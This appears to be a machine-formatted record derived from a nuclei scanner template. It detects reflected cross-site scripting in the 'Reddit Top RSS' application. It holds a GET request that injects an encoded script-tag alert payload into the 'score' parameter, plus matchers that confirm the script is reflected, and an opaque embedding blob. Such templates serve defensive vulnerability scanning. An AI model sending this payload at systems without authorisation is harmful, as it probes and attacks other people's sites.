# Slot: cf4ebe0baddc4ee0
## Domain
security/nuclei/high

## Invariant
Reddit Top RSS - Cross-Site Scripting

## Context
tags: reddit, rss, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/vulnerabilities/other/reddittop-rss-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?subreddit=news&score=2134%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['value="2134"><script>alert(document.domain)</script>" min="0"'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6O/29hj4+wv5AQIOCBsS//UM+AkSCQDhAQD17PDh+N8EBAL+/fkQBA34+AjvAAAU+Q0MAQQLDvsSDf/79RHYFQgH/Qfr/QgC8BoFDwXq+Qf8B/L5DPwNFRcIAPEp9u75Df73f/oHEOwU8QHt/QT8+xHnCuoLBBD99god9woQARz4FvoB/wjxEhH4FfL59v/p/wbzDfX0/hn07O8DB+z+9v3y+B8FwgUVBQLwAPXsA/4OBxMaDez0Gwj/9AUIEP3r7//+HQYPCv4WC/AB8/0M+gwR9gQF8evs/B0RBfj8743wAv337wj+BCUjC/DOBwED7Q7y++4H6BH7GyYE8f/4DeIHBQwFAQHw9/nlA/T33iT7EAP7Hgn/+PT3Dg748fkJ+AAAEvvwIf0K+xbzAwYQCgQU/AIH5gMXBPj05vcV9qQCEgT9+hDW6xgTIAQB+xP/AQYB9wQ0F/f/8hUD9/D//gD6BgT/B/rlDuf2B+4L9xfzAPzhBv8TBuwF8P7/Dwvr

## Metadata
- source: marked
- severity: high
